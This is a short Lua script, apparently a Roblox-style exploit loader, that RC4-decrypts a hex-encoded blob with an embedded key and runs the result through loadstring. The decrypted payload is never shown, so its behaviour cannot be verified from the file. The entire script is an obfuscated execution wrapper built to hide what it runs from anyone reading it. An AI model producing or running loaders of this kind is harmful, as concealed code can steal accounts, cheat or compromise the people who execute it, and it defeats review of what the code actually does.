--[[ ⚓ El Capitan on top ]]
local k="e10fb0091d0e9165ccc2897bd38217f0953ab761f1cbb8d0f555cf1c3ecb6c3c"
local d="f18abc112abeed89051fc14ceb9ea470eb7b75e07863efab2caa2b11fec79f5c5155e749af401a2c3875dae98fdb9970a38772cc6ecfee78940e146898494072d9be28e2745bdbc74a87f7618eae0aaf7db990c8bdb5ed04f9816765e7d1160b75d89c20acab608cba7388d63a4b85ee8ca057fa516ae007d96e7304319bf0b82a81ca9f5f9b02fa440c603e3e6a36c550c77e08677bcf9448bc07d294d7c0f012d19567bab0ea19d605641ed4cf67362dca3ee65a9d5a533a153998a222b79cd31dec0b9b266a957d0376157f55a930a52eef596254c0b8160767609edef4ed3360a0c347cb257b9de6e7a8cf0bb222cf16db8e7bfc58722f795833f643d04a75881cfd4e92abafb358d161e316a9983d1d4b45576798ad46380a74a63672706128d03187764aa6163e81f17b"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
